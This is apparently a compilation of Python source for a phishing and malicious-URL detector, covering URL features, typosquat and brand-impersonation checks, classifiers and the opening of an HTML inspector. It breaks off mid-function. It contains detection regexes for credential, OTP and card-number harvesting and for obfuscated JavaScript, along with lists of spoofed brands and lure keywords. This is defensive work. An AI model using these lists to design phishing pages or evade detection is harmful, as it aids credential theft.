"""TỔNG HỢP TOÀN BỘ MÃ NGUỒN THUẬT TOÁN HỆ THỐNG PHÁT HIỆN URL ĐỘC HẠI (web-evidence-v4).

Gồm đầy đủ 14 tệp thuật toán, xử lý dữ liệu, vòng lặp Active Learning, xác thực SHA-256 và benchmark Tầng 3.
"""
from __future__ import annotations

#==================================================================================================
# PHẦN 1 — TRÍCH XUẤT ĐẶC TRƯNG URL & CHUẨN HÓA CANONICAL (TẦNG 1)
# Tệp gốc: src/features.py (581 dòng)
#==================================================================================================
"""Lexical & security URL feature extraction and Scikit-Learn custom transformer."""

# [đã khai báo ở đầu tệp] from __future__ import annotations

import ipaddress
import math
import re
from collections import Counter
from difflib import SequenceMatcher
from functools import lru_cache
from typing import Iterable, Sequence
from urllib.parse import parse_qsl, urlencode, urlparse

import numpy as np

try:
    from publicsuffixlist import PublicSuffixList as _PublicSuffixList
    _ICANN_PSL = _PublicSuffixList(only_icann=True)
    _PRIVATE_PSL = _PublicSuffixList()
except ImportError:
    _ICANN_PSL = None
    _PRIVATE_PSL = None

try:
    from sklearn.base import BaseEstimator, TransformerMixin
except ImportError:  # Allows offline unit testing of lexical extraction without sklearn
    class BaseEstimator:  # type: ignore[no-redef]
        pass

    class TransformerMixin:  # type: ignore[no-redef]
        def fit_transform(self, X, y=None, **fit_params):
            return self.fit(X, y, **fit_params).transform(X)


SUSPICIOUS_KEYWORDS: tuple[str, ...] = (
    "login",
    "signin",
    "verify",
    "update",
    "account",
    "secure",
    "banking",
    "bank",
    "paypal",
    "confirm",
    "password",
    "admin",
    "free",
    "bonus",
    "wallet",
    "webscr",
    "ebayisapi",
    "xacthuc",
    "capnhat",
    "sinhtrachoc",
    "khoataikhoan",
    "nhantien",
    "trungthuong",
    "ekyc",
    "otp",
)

SHORTENER_DOMAINS: frozenset[str] = frozenset(
    {
        "bit.ly",
        "tinyurl.com",
        "t.co",
        "goo.gl",
        "ow.ly",
        "is.gd",
        "buff.ly",
        "cutt.ly",
        "rb.gy",
        "shorturl.at",
    }
)

# Common high-value target brands often spoofed via typosquatting or subdomain abuse
POPULAR_BRANDS: tuple[str, ...] = (
    "google",
    "facebook",
    "youtube",
    "paypal",
    "amazon",
    "apple",
    "microsoft",
    "netflix",
    "instagram",
    "linkedin",
    "twitter",
    "github",
    "claude",
    "openai",
    "chatgpt",
    "binance",
    "coinbase",
    "dropbox",
    "adobe",
    "yahoo",
    "ebay",
    "chase",
    "wellsfargo",
    "vietcombank",
    "techcombank",
    "vietinbank",
    "bidv",
    "agribank",
    "mbbank",
    "vpbank",
    "acb",
    "sacombank",
    "tpbank",
    "hdbank",
    "vib",
    "shb",
    "ocb",
    "msb",
    "eximbank",
    "seabank",
    "momo",
    "zalopay",
    "vnpay",
    "viettelmoney",
    "napas",
    "chinhphu",
    "dichvucong",
    "vneid",
    "bocongan",
    "gdt",
    "thuedientu",
    "baohiemxahoi",
    "bhxh",
    "evn",
    "shopee",
    "lazada",
)
_POPULAR_BRAND_SET: frozenset[str] = frozenset(POPULAR_BRANDS)
# Seed references for exact labels. Absence from this list is not proof of abuse.
BRAND_SITES = {
    "vietcombank": ("vietcombank.com.vn",), "mbbank": ("mbbank.com.vn",),
    "techcombank": ("techcombank.com", "techcombank.com.vn"),
    "vietinbank": ("vietinbank.vn",), "bidv": ("bidv.com.vn",),
    "paypal": ("paypal.com",), "github": ("github.com",),
    "google": (
        "google.com", "google.com.vn", "google.co.uk", "google.co.jp", "google.co.in",
        "google.com.au", "google.com.sg", "google.de", "google.fr", "google.ca",
        "google.co.kr", "google.com.tw", "google.com.br",
    ), "microsoft": ("microsoft.com",),
    "apple": ("apple.com",), "openai": ("openai.com",), "chatgpt": ("chatgpt.com",),
    "claude": ("claude.ai",), "facebook": ("facebook.com",),
}


def unexpected_brand_site(hostname: str) -> str | None:
    host = hostname.lower().rstrip(".")
    label = split_domain_parts(host)[1]
    sites = BRAND_SITES.get(label, ())
    if sites and not any(host == site or host.endswith("." + site) for site in sites):
        return label
    return None
_TWO_PART_SLDS: frozenset[str] = frozenset(
    {
        "com.vn",
        "gov.vn",
        "edu.vn",
        "org.vn",
        "net.vn",
        "biz.vn",
        "info.vn",
        "co.uk",
        "ac.uk",
        "gov.uk",
        "org.uk",
        "co.jp",
        "ne.jp",
        "or.jp",
        "com.au",
        "net.au",
        "org.au",
        "co.in",
        "net.in",
        "org.in",
        "com.br",
        "org.br",
        "co.id",
        "or.id",
        "ac.id",
        "com.sg",
        "edu.sg",
        "com.cn",
        "net.cn",
        "org.cn",
        "co.kr",
        "or.kr",
        "com.tw",
        "com.hk",
        "com.my",
        "co.th",
        "com.ph",
        "com.mx",
        "co.za",
        "com.tr",
        "co.nz",
        "com.ar",
    }
)

_BRAND_TOKEN_RE = re.compile(
    r"(?<![a-z0-9])(" + "|".join(re.escape(b) for b in POPULAR_BRANDS) + r")(?![a-z0-9])"
)
_TRACKING_QUERY_KEYS: frozenset[str] = frozenset(
    {
        "utm_source",
        "utm_medium",
        "utm_campaign",
        "utm_term",
        "utm_content",
        "utm_id",
        "gclid",
        "fbclid",
        "mc_cid",
        "mc_eid",
        "igshid",
    }
)

SUSPICIOUS_TLDS: frozenset[str] = frozenset(
    {
        "xyz",
        "top",
        "tk",
        "ml",
        "ga",
        "cf",
        "gq",
        "click",
        "work",
        "loan",
        "zip",
        "mov",
        "buzz",
        "fit",
        "rest",
        "icu",
        "surf",
    }
)

FEATURE_NAMES: tuple[str, ...] = (
    "url_length",
    "hostname_length",
    "path_length",
    "num_dots",
    "num_hyphens",
    "num_underscores",
    "num_slashes",
    "num_question_marks",
    "num_equals",
    "num_at",
    "num_ampersands",
    "num_percent",
    "num_digits",
    "digit_ratio",
    "domain_entropy",
    "has_ip_address",
    "subdomain_count",
    "suspicious_keyword_count",
    "has_shortener",
    "url_entropy",
    "typosquat_similarity",
    "brand_in_subdomain_or_path",
    "suspicious_tld",
)

_IPV4_PREFIX_RE = re.compile(r"^\d{1,3}(\.\d{1,3}){3}$")
_HOMOGLYPH_TRANS = str.maketrans({"0": "o", "1": "l", "3": "e", "5": "s", "$": "s"})


def _normalize_homoglyphs(label: str) -> str:
    """Fold common visual lookalikes (0->o, 1->l, cl->d, rn->m) for typo checks."""
    folded = label.translate(_HOMOGLYPH_TRANS)
    return folded.replace("cl", "d").replace("rn", "m").replace("vv", "w")


_NORMALIZED_BRANDS: dict[str, str] = {_normalize_homoglyphs(b): b for b in POPULAR_BRANDS}


def _normalize_url(raw_url: object) -> str:
    if raw_url is None:
        return ""
    return str(raw_url).strip()


def _safe_urlparse(url: str):
    """Parse URL reliably even when scheme (http/https) is missing."""
    candidate = url if "://" in url else f"http://{url}"
    try:
        return urlparse(candidate)
    except ValueError:
        return urlparse("")


def _shannon_entropy(text: str) -> float:
    if not text:
        return 0.0
    counts = Counter(text)
    length = len(text)
    return -sum((c / length) * math.log2(c / length) for c in counts.values())


def _is_ip_host(hostname: str) -> int:
    if not hostname:
        return 0
    clean = hostname.strip("[]")
    if _IPV4_PREFIX_RE.match(clean):
        try:
            ipaddress.ip_address(clean)
            return 1
        except ValueError:
            return 0
    try:
        ipaddress.IPv6Address(clean)
        return 1
    except ValueError:
        return 0


@lru_cache(maxsize=65536)
def _find_typosquat_match(sld: str) -> tuple[str, float] | None:
    """Return (brand, similarity) when an SLD visually imitates a known brand."""
    if not sld or len(sld) < 4 or sld in _POPULAR_BRAND_SET:
        return None

    normalized = _normalize_homoglyphs(sld)
    matched_brand = _NORMALIZED_BRANDS.get(normalized)
    if matched_brand is not None and matched_brand != sld:
        return matched_brand, 1.0

    best = 0.0
    best_brand = ""
    sld_len = len(sld)
    for brand in POPULAR_BRANDS:
        if len(brand) < 4:
            continue
        if abs(sld_len - len(brand)) <= 2:
            ratio = SequenceMatcher(None, sld, brand).ratio()
            if ratio > best:
                best = ratio
                best_brand = brand
                if best >= 0.95:
                    break
    if (best >= 0.84 or (best >= 0.80 and best_brand and sld[0] == best_brand[0])) and best_brand:
        return best_brand, best
    return None


@lru_cache(maxsize=65536)
def _typosquat_score(sld: str) -> float:
    """Return max lookalike similarity (0.0..1.0) if SLD imitates a known brand."""
    match = _find_typosquat_match(sld)
    return match[1] if match is not None else 0.0


@lru_cache(maxsize=65536)
def split_domain_parts(hostname: str) -> tuple[str, str, str, int]:
    """Return (subdomain, sld, tld, subdomain_count) using ICANN PSL with multi-part TLD fallback."""
    clean = (hostname or "").lower().strip(".")
    parts = [p for p in clean.split(".") if p]
    if not parts:
        return "", "", "", 0
    if len(parts) == 1:
        return "", parts[0], "", 0

    suffix_labels = 1
    if _ICANN_PSL is not None:
        ps = _ICANN_PSL.publicsuffix(clean, accept_unknown=False)
        if ps:
            ps_parts = [p for p in ps.split(".") if p]
            if 1 <= len(ps_parts) < len(parts):
                suffix_labels = len(ps_parts)
    if suffix_labels == 1 and len(parts) >= 3 and ".".join(parts[-2:]) in _TWO_PART_SLDS:
        suffix_labels = 2

    sld_idx = len(parts) - suffix_labels - 1
    if sld_idx < 0:
        return "", parts[0], parts[-1], 0
    sub = ".".join(parts[:sld_idx])
    return sub, parts[sld_idx], parts[-1], sld_idx


@lru_cache(maxsize=65536)
def extract_registered_domain(hostname: str, *, include_private: bool = False) -> str:
    """Return the registrable domain (eTLD+1). Uses private PSL when separating shared hosts."""
    host = (hostname or "").lower().strip(".")
    if not host or ":" in host or _is_ip_host(host):
        return host
    psl = _PRIVATE_PSL if include_private else _ICANN_PSL
    if psl is not None:
        priv = psl.privatesuffix(host)
        if priv:
            return priv
    sub, sld, _, _ = split_domain_parts(host)
    if not sld:
        return host
    prefix = f"{sub}." if sub else ""
    return host[len(prefix):] if prefix and host.startswith(prefix) else host


def detect_domain_typosquat(hostname: str) -> tuple[str, float] | None:
    """Check whether a hostname's second-level domain imitates a known brand."""
    clean_host = (hostname or "").strip().lower()
    if not clean_host or _is_ip_host(clean_host):
        return None
    _, sld, _, _ = split_domain_parts(clean_host)
    return _find_typosquat_match(sld)


def detect_brand_impersonation_in_domain(hostname: str) -> str | None:
    """Detect non-official domains embedding a known brand/agency token (e.g. mbbank-verify.com, vneid-gov.xyz)."""
    clean_host = (hostname or "").strip().lower()
    if not clean_host or _is_ip_host(clean_host):
        return None
    sub, sld, _, _ = split_domain_parts(clean_host)
    if not sld or sld in _POPULAR_BRAND_SET:
        return unexpected_brand_site(clean_host)
    tokens = set(re.split(r"[-_.]", f"{sub}.{sld}" if sub else sld))
    for brand in POPULAR_BRANDS:
        if brand in tokens:
            return brand
    return None


def _strip_tracking_params(rest: str) -> str:
    """Drop pure analytics query keys (utm_*, fbclid, gclid) unless their value embeds a URL."""
    if "?" not in rest:
        return rest
    path_part, _, tail = rest.partition("?")
    query_part, hash_sep, frag_part = tail.partition("#")
    if not query_part:
        return rest
    pairs = parse_qsl(query_part, keep_blank_values=True)
    if not any(k in _TRACKING_QUERY_KEYS for k, _ in pairs):
        return rest
    kept = [
        (k, v)
        for k, v in pairs
        if not (
            k in _TRACKING_QUERY_KEYS
            and "://" not in v
            and "@" not in v
            and not v.startswith(("http", "//"))
        )
    ]
    new_q = urlencode(kept, doseq=True) if kept else ""
    rebuilt = f"{path_part}?{new_q}" if new_q else path_part
    return f"{rebuilt}{hash_sep}{frag_part}" if hash_sep else rebuilt


def canonicalize_url_for_ml(raw_url: object) -> str:
    """Normalize the authority without removing non-default ports or editing path/query ports."""
    u = _normalize_url(raw_url).lower()
    scheme = ""
    for prefix in ("https://", "http://", "ftp://"):
        if u.startswith(prefix):
            scheme = prefix[:-3]
            u = u[len(prefix) :]
            break
    authority = re.split(r"[/#?]", u, maxsplit=1)[0]
    user, at, host = authority.rpartition("@")
    name, colon, port = host.rpartition(":")
    if colon and port.isascii() and port.isdigit() and len(port) <= 5:
        default = {"https": (443,), "http": (80,), "ftp": (21,), "": (80,443)}
        suffix = "" if int(port) in default[scheme] else colon + port
    else:
        name, suffix = host, ""
    name = name.removesuffix(".").removeprefix("www.")
    rest = _strip_tracking_params(u[len(authority):])
    return (user + at + name + suffix + rest).rstrip("/")


def extract_url_features(raw_url: object) -> list[float]:
    """Extract 23 scheme-invariant lexical and security features from a canonicalized URL."""
    url = canonicalize_url_for_ml(raw_url)
    parsed = _safe_urlparse(url)

    hostname = (parsed.hostname or "").lower()
    if hostname.startswith("www."):
        hostname = hostname[4:]
    path = (parsed.path or "").rstrip("/")

    url_len = len(url)
    digits = sum(ch.isdigit() for ch in url)
    digit_ratio = (digits / url_len) if url_len > 0 else 0.0

    domain_entropy = float(_shannon_entropy(hostname))
    has_ip = float(_is_ip_host(hostname))

    if hostname and not has_ip:
        sub_part, sld, tld, sub_cnt = split_domain_parts(hostname)
        subdomain_count = float(sub_cnt)
    else:
        sub_part, sld, tld, subdomain_count = "", "", "", 0.0

    keyword_hits = sum(1 for kw in SUSPICIOUS_KEYWORDS if kw in url)
    has_shortener = 1.0 if hostname in SHORTENER_DOMAINS else 0.0

    typosquat_sim = _typosquat_score(sld)
    suspicious_tld = 1.0 if tld in SUSPICIOUS_TLDS else 0.0

    sub_and_path = f"{sub_part} {path}"
    brand_in_sld_compound = (
        sld not in _POPULAR_BRAND_SET and detect_brand_impersonation_in_domain(hostname) is not None
    )
    brand_abused = (
        1.0
        if (brand_in_sld_compound or (sld not in _POPULAR_BRAND_SET and bool(_BRAND_TOKEN_RE.search(sub_and_path))))
        else 0.0
    )

    return [
        float(url_len),
        float(len(hostname)),
        float(len(path)),
        float(url.count(".")),
        float(url.count("-")),
        float(url.count("_")),
        float(url.count("/")),
        float(url.count("?")),
        float(url.count("=")),
        float(url.count("@")),
        float(url.count("&")),
        float(url.count("%")),
        float(digits),
        float(digit_ratio),
        domain_entropy,
        has_ip,
        subdomain_count,
        float(keyword_hits),
        has_shortener,
        float(_shannon_entropy(url)),
        float(typosquat_sim),
        brand_abused,
        suspicious_tld,
    ]


def extract_url_features_batch(urls: Iterable[object]) -> np.ndarray:
    """Convert an iterable of URL strings into a 2D float64 NumPy array."""
    rows = [extract_url_features(u) for u in urls]
    if not rows:
        return np.empty((0, len(FEATURE_NAMES)), dtype=np.float64)
    return np.asarray(rows, dtype=np.float64)


class URLLexicalTransformer(BaseEstimator, TransformerMixin):
    """Scikit-Learn custom transformer extracting 23 lexical & security features from URLs."""

    def fit(self, X: Sequence[object], y=None):  # noqa: N803
        return self

    def transform(self, X: Sequence[object]) -> np.ndarray:  # noqa: N803
        if hasattr(X, "to_numpy"):
            values = X.to_numpy().ravel()
        elif isinstance(X, np.ndarray):
            values = X.ravel()
        else:
            values = list(X)
        return extract_url_features_batch(values)

    def get_feature_names_out(self, input_features=None) -> np.ndarray:
        return np.asarray(FEATURE_NAMES, dtype=object)


def cast_float32(X) -> np.ndarray:  # noqa: N803
    """Cast feature matrices to float32 to halve RAM footprint on full-dataset runs."""
    return np.asarray(X, dtype=np.float32)


def strip_scheme_for_tfidf(urls: Iterable[object]) -> list[str]:
    """Normalize URL strings for TF-IDF using the exact canonicalizer."""
    return [canonicalize_url_for_ml(raw) for raw in urls]

#==================================================================================================
# PHẦN 2 — MÔ HÌNH URLDetector, WebDetector (MONOTONE), MonotoneContent & TRỌNG SỐ MIỀN GỐC
# Tệp gốc: src/evidence_models.py (251 dòng)
#==================================================================================================
"""Evidence-aware estimators used both for deployment and for group evaluation."""
from collections import Counter
from urllib.parse import urlsplit

import numpy as np
from scipy.optimize import minimize
from scipy.special import expit
from sklearn.base import BaseEstimator, ClassifierMixin
from sklearn.linear_model import LogisticRegression
from sklearn.pipeline import make_pipeline
from sklearn.preprocessing import StandardScaler

from src.features import (BRAND_SITES, POPULAR_BRANDS, SUSPICIOUS_TLDS, canonicalize_url_for_ml, detect_domain_typosquat,
                          detect_brand_impersonation_in_domain, extract_registered_domain, split_domain_parts,
                          unexpected_brand_site, _is_ip_host)
from src.layer2_inspector import LAYER2_FEATURE_NAMES, _is_shared_free_hosting

# Sparse country/industry suffixes have unreliable label frequencies. Learn the
# fallback from registrable names, excluding suffix identity and any URL path.
MIN_SUFFIX_EXAMPLES = 10
REQUEST_TERMS = ("login", "verify", "secure", "update", "account", "confirm", "wallet",
                 "claim", "password", "unlock", "reward", "signin", "banking", "otp",
                 "xacthuc", "xacminh", "capnhat", "nhantien", "trungthuong", "dangnhap")


def suffix_of(host):
    sub, label, _, _ = split_domain_parts(host)
    return host[len(sub) + bool(sub) + len(label) + 1:]


def root_fields(host):
    _, label, _, _ = split_domain_parts(host)
    letters = max(1, len(label))
    return [letters, len(set(label)) / letters]


def simple_root(url):
    if not url or not url.replace(".", "").isalpha() or _is_ip_host(url):
        return False
    sub, label, suffix, _ = split_domain_parts(url)
    if label in POPULAR_BRANDS and url not in BRAND_SITES.get(label, ()):
        return False
    if any(term in label for term in REQUEST_TERMS):
        return False
    if len(label) >= 5 and sum(c in "aeiou" for c in label) * 6 < len(label):
        return False
    return bool(label and suffix and not sub and suffix not in SUSPICIOUS_TLDS
                and not _is_shared_free_hosting(url) and not detect_brand_impersonation_in_domain(url))


class URLDetector(ClassifierMixin, BaseEstimator):
    """Retain the trained URL pipeline and fit a suffix-independent branch on train only."""

    def __init__(self, pipeline):
        self.pipeline = pipeline

    def fit_root(self, urls, labels, extra_roots=()):
        pairs = list(zip(urls, labels))
        roots = [(h, int(y)) for u, y in pairs
                 if simple_root(h := canonicalize_url_for_ml(u))]
        self.counts_ = Counter(h.split(".", 1)[1] for h, _ in roots)
        # Sparse suffixes alone do not justify a downgrade. Require independent
        # benign support from training hosts or the isolated reference sample.
        self.supported_ = set()
        for url, y in pairs:
            if not y:
                try:
                    host = urlsplit(url if "://" in url else "http://" + url).hostname
                    if host:
                        self.supported_.add(suffix_of(host))
                except ValueError:
                    continue
        self.extra_hosts_ = frozenset(h for h in extra_roots if simple_root(h))
        self.supported_.update(map(suffix_of, self.extra_hosts_))
        roots.extend((h, 0) for h in sorted(self.extra_hosts_))
        self.roots_ = make_pipeline(StandardScaler(), LogisticRegression(C=.01))
        self.roots_.fit([root_fields(h) for h, _ in roots], [y for _, y in roots])
        self.classes_ = np.array([0, 1])
        return self

    def fit(self, X, y, extra_roots=()):
        self.pipeline.fit(X, y)
        return self.fit_root(X, y, extra_roots)

    def predict_proba(self, X):
        urls = list(X)
        p = self.pipeline.predict_proba(urls)[:, 1].copy()
        ix, fields = [], []
        for i, raw in enumerate(urls):
            url = canonicalize_url_for_ml(raw)
            authority = url.split("/", 1)[0].split("?", 1)[0].split("#", 1)[0].rsplit("@", 1)[-1]
            host = authority.split("]", 1)[0].lstrip("[") if authority.startswith("[") else authority.split(":", 1)[0]
            match = detect_domain_typosquat(host)
            if match and match[1] >= .99:
                # Exact lookalike after glyph folding. A risk floor, not a fitted probability.
                p[i] = max(p[i], .80)
            elif unexpected_brand_site(host):
                # Exact high-value brand SLD on a non-official TLD (e.g., mbbank.ai, paypal.app).
                p[i] = max(p[i], .70)
            elif (not match and simple_root(url) and suffix_of(host) in self.supported_
                  and self.counts_[suffix_of(host)] < MIN_SUFFIX_EXAMPLES):
                ix.append(i)
                fields.append(root_fields(host))
        if ix:
            p[ix] = self.roots_.predict_proba(fields)[:, 1]
        return np.column_stack((1-p, p))

    def predict(self, X):
        return (self.predict_proba(X)[:, 1] >= .5).astype(int)


def host_weights(hosts, y):
    """Equal total weight per host/group within each class, preserving class mass."""
    keys = list(zip(hosts, y))
    counts = Counter(keys)
    totals = Counter(y)
    distinct = Counter(label for _, label in counts)
    return np.array([totals[k[1]] / (distinct[k[1]] * counts[k]) for k in keys])


def root_domain_weights(hosts, y):
    """Equal total weight per registrable root domain (eTLD+1) within each class.

    Prevents a single multi-subdomain campaign (e.g., 63 *.wcomhost.com hosts)
    from receiving 63x the weight of an independent domain during fitting.
    """
    roots = [extract_registered_domain(h) for h in hosts]
    return host_weights(roots, y)


class MonotoneContent:
    """Constrained log-loss with class-prior normalization and positive security priors."""
    def fit(self, X, y, weights):
        X = np.asarray(X, dtype=float)
        y = np.asarray(y, dtype=float)
        w = np.asarray(weights, dtype=float).copy()
        # Keep effective positive prior at 25% so capping a dominant campaign
        # does not depress the monotone content risk flags below threshold.
        pos = y == 1
        neg = ~pos
        if pos.any() and neg.any():
            total = float(w.sum())
            w[neg] *= (0.75 * total) / max(float(w[neg].sum()), 1e-9)
            w[pos] *= (0.25 * total) / max(float(w[pos].sum()), 1e-9)

        def loss(theta):
            logits = X @ theta[1:] + theta[0]
            residual = w * (expit(logits) - y)
            value = w @ (np.logaddexp(0., logits) - y*logits) + 2.0*(theta[1:] @ theta[1:])
            return value, np.r_[residual.sum(), X.T @ residual + 4.0*theta[1:]]

        opt = minimize(loss, np.zeros(X.shape[1]+1), jac=True, method="L-BFGS-B",
                       bounds=[(None,None)] + [(.35,None)] * X.shape[1])
        if not opt.success:
            raise ValueError(opt.message)
        self.intercept_ = opt.x[:1]
        self.coef_ = opt.x[None,1:]
        return self

    def predict_proba(self, X):
        p = expit(np.asarray(X) @ self.coef_[0] + self.intercept_[0])
        return np.column_stack((1-p,p))


class WebDetector(ClassifierMixin, BaseEstimator):
    """Use an HTML-only model when TLS metadata was not observed.

    Fit on the same training fold with certificate fields masked. Omit page size
    and asset counts, which otherwise act as proxies for failed page downloads.
    """
    fields = tuple(LAYER2_FEATURE_NAMES.index(s) for s in (
        "typosquat_similarity", "brand_title_mismatch", "has_password_form",
        "external_form_action"))

    DEFAULT_DROP_INDICES = (1, 2, 3, 15)
    # Stricter subset also dropping page-richness proxies (hidden_css_hits,
    # title_length, num_script_tags, external_resource_count) when retraining
    # on imbalanced crawl snapshots.
    STRICT_DROP_INDICES = (1, 2, 3, 12, 14, 15, 17, 18)
    _MONOTONE_MAP = {
        0: -1,  # ssl_valid_flag: valid SSL should not increase risk
        7: 1,   # typosquat_similarity: higher similarity should not decrease risk
        8: 1,   # brand_title_mismatch: mismatch should not decrease risk
        10: 1,  # external_form_action: external submission should not decrease risk
        11: 1,  # hidden_iframes: hidden iframes should not decrease risk
    }

    def __init__(self, ensemble, drop_indices: tuple[int, ...] = DEFAULT_DROP_INDICES):
        self.ensemble = ensemble
        self.drop_indices = tuple(drop_indices)

    @classmethod
    def monotonic_constraints(cls, drop_indices: tuple[int, ...] = DEFAULT_DROP_INDICES) -> list[int]:
        """Return scikit-learn monotonic_cst vector matching the kept columns of X."""
        dropped = set(drop_indices)
        return [
            cls._MONOTONE_MAP.get(i, 0)
            for i in range(len(LAYER2_FEATURE_NAMES))
            if i not in dropped
        ]

    @classmethod
    def _content(cls, X):
        return (X[:, cls.fields] > 0).astype(float)

    def _select_columns(self, X):
        drop = getattr(self, "drop_indices", self.DEFAULT_DROP_INDICES)
        return np.delete(X, list(drop), axis=1)

    @staticmethod
    def stable_columns(X):
        # Backward-compatible helper matching the deployed 17-column schema.
        return np.delete(X, [1, 2, 3, 15], axis=1)

    def fit(self, X, y, sample_weight=None):
        X = np.asarray(X)
        y = np.asarray(y)
        weights = np.ones(len(y)) if sample_weight is None else np.asarray(sample_weight)
        self.ensemble.fit(self._select_columns(X), y, sample_weight=weights)
        ok = (X[:, 5] >= 200) & (X[:, 5] < 300) & (X[:, 15] > 0)
        self.content_ = MonotoneContent().fit(self._content(X[ok]), y[ok], weights[ok])
        self.n_features_in_ = X.shape[1]
        self.classes_ = np.array([0, 1])
        return self

    def predict_proba(self, X):
        X = np.asarray(X)
        missing = (X[:, 0] < 0) | ((X[:, 0] == 1) & (X[:, 1] < 0) & (X[:, 2] < 0))
        out = np.empty((len(X), 2))
        if missing.any():
            out[missing] = self.content_.predict_proba(self._content(X[missing]))
        if (~missing).any():
            X_pres = X[~missing]
            p_ens = self.ensemble.predict_proba(self._select_columns(X_pres))[:, 1]
            # Enforce security-flag monotonicity: when hard content phishing indicators
            # fire (brand mismatch, typosquatting, or password form submitting externally),
            # page richness must not drag p2 below the monotone content prior.
            hard_flag = (
                (X_pres[:, 7] >= 0.76)
                | (X_pres[:, 8] > 0)
                | ((X_pres[:, 9] > 0) & (X_pres[:, 10] > 0))
            )
            if hard_flag.any():
                p_cont = self.content_.predict_proba(self._content(X_pres[hard_flag]))[:, 1]
                p_ens = p_ens.copy()
                p_ens[hard_flag] = np.maximum(p_ens[hard_flag], p_cont)
            out[~missing] = np.column_stack((1.0 - p_ens, p_ens))
        return out

    def predict(self, X):
        return (self.predict_proba(X)[:, 1] >= .5).astype(int)

#==================================================================================================
# PHẦN 3 — THANH TRA WEB AN TOÀN, CHỐNG SSRF, STACKING & PHÂN MỨC (TẦNG 2)
# Tệp gốc: src/layer2_inspector.py (1038 dòng)
#==================================================================================================
"""Layer-2 safe deep inspector for URLs (DNS, SSL/TLS, redirects, HTML/CSS/JS heuristics).

Only reads metadata and bounded raw text/html (never executes JavaScript or downloads
executable binaries) so it can safely refine Layer-1 URL predictions.
"""

# [đã khai báo ở đầu tệp] from __future__ import annotations

import ipaddress
import re
import socket
import ssl
import zlib
from dataclasses import dataclass, field
from datetime import datetime, timezone
from html.parser import HTMLParser
from http.client import HTTPConnection, HTTPException, HTTPSConnection
from typing import Any
from urllib.error import HTTPError, URLError
from urllib.parse import urljoin, urlparse
from urllib.request import (
    HTTPHandler,
    HTTPRedirectHandler,
    HTTPSHandler,
    ProxyHandler,
    Request,
    build_opener,
)

try:
    import certifi as _certifi
except ImportError:
    _certifi = None

try:
    from publicsuffixlist import PublicSuffixList
    _SUFFIXES: PublicSuffixList | None = PublicSuffixList()
except ImportError:
    _SUFFIXES = None

from src.features import (
    POPULAR_BRANDS,
    detect_brand_impersonation_in_domain,
    detect_domain_typosquat,
    extract_registered_domain,
    unexpected_brand_site,
    split_domain_parts,
)

MAX_HTML_BYTES = 512_000
DEFAULT_THRESHOLD = 0.47
WARNING_THRESHOLD = 0.35
POLICY_VERSION = "web-evidence-v4"
_ALLOWED_WEB_PORTS: frozenset[int] = frozenset({80, 443, 8000, 8080, 8443})
_SENSITIVE_FIELD = re.compile(
    r"pass(?:word|wd|code)|pwd|mật\s*khẩu|pin[-_ ]?code|"
    r"otp|one[-_ ]?time[-_ ]?code|cc-(?:number|csc)|card[-_ ]?(?:number|no)|cvv|cvc|"
    r"security.code|verification.code|mã xác (?:thực|minh)|số thẻ", re.I)
_SENSITIVE_PROMPT = re.compile(
    r"\b(?:nhập|gửi|điền|cung cấp|chia sẻ|xác nhận|enter|submit|provide|send|share)\b[^.!?\n]{0,65}?"
    r"\b(?:otp|mật khẩu|mã xác (?:thực|minh)|số thẻ|password|verification code|card number)\b", re.I)
_TITLE_BRAND = re.compile(r"(?<!\w)(" + "|".join(map(re.escape, POPULAR_BRANDS)) + r")(?!\w)", re.I)
_HIDDEN_CSS_RE = re.compile(r"display\s*:\s*none|visibility\s*:\s*hidden|opacity\s*:\s*0(?:\.0+)?\b", re.I)
_SUSPICIOUS_JS_PATTERNS: tuple[tuple[str, str], ...] = (
    ("eval(", "Dùng hàm eval() thực thi mã động"),
    ("atob(", "Giải mã Base64 (atob) che giấu nội dung"),
    ("fromcharcode", "Ghép ký tự bằng fromCharCode để làm rối mã"),
    ("unescape(", "Giải mã chuỗi unescape() đáng ngờ"),
    ("window.location", "Chuyển hướng trang bằng JavaScript"),
    ("oncontextmenu", "Khóa chuột phải chống người dùng kiểm tra nguồn"),
)


class _PageStructureParser(HTMLParser):
    """Lightweight HTML parser collecting title, forms, password fields, iframes, and scripts."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self._in_title = False
        self._got_page_title = False
        self._svg_depth = 0
        self._in_script = False
        self._in_style = False
        self.title_parts: list[str] = []
        self.extra_titles: list[list[str]] = []
        self.forms: list[str] = []
        self.base_href = ""
        self.form_ids: dict[str, int] = {}
        self.active_form: int | None = None
        self.password_forms: list[tuple[str, int | None]] = []
        self.password_inputs: int = 0
        self.has_sensitive_input = False
        self.sensitive_request = False
        self.hidden_iframes: int = 0
        self.total_iframes: int = 0
        self.hidden_style_hits: int = 0
        self.script_texts: list[str] = []
        self.style_texts: list[str] = []
        self.external_urls: list[str] = []
        self.script_tag_count: int = 0
        self.icon_urls: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        tag_l = tag.lower()
        attr_map = {k.lower(): (v or "") for k, v in attrs}
        style_val = attr_map.get("style", "")
        if style_val and _HIDDEN_CSS_RE.search(style_val):
            self.hidden_style_hits += 1

        if tag_l == "svg":
            self._svg_depth += 1
        elif tag_l == "title" and self._svg_depth == 0:
            if self._got_page_title:
                self.extra_titles.append([])
            self._in_title = True
        elif tag_l == "script":
            self._in_script = True
            self.script_tag_count += 1
            if attr_map.get("src"):
                self.external_urls.append(attr_map["src"])
        elif tag_l == "style":
            self._in_style = True
        elif tag_l == "base" and not self.base_href:
            self.base_href = attr_map.get("href", "")
        elif tag_l == "form":
            self.active_form = len(self.forms)
            if attr_map.get("id"):
                self.form_ids.setdefault(attr_map["id"], self.active_form)
            self.forms.append(attr_map.get("action", ""))
        elif tag_l == "input":
            hints = " ".join(attr_map.get(k, "") for k in ("name", "id", "placeholder", "autocomplete", "aria-label"))
            if attr_map.get("type", "").lower() != "hidden" and _SENSITIVE_FIELD.search(hints):
                self.has_sensitive_input = True
            if attr_map.get("type", "").lower() == "password":
                self.password_inputs += 1
                self.password_forms.append((attr_map.get("form", ""), self.active_form))
        elif tag_l == "iframe":
            self.total_iframes += 1
            try:
                tag_src = urlparse(attr_map.get("src", ""))
                if tag_src.hostname in ("www.googletagmanager.com", "googletagmanager.com") and tag_src.path == "/ns.html":
                    return
            except ValueError:
                pass
            width = attr_map.get("width", "").strip()
            height = attr_map.get("height", "").strip()
            if width in {"0", "0px", "1", "1px"} or height in {"0", "0px", "1", "1px"} or _HIDDEN_CSS_RE.search(style_val):
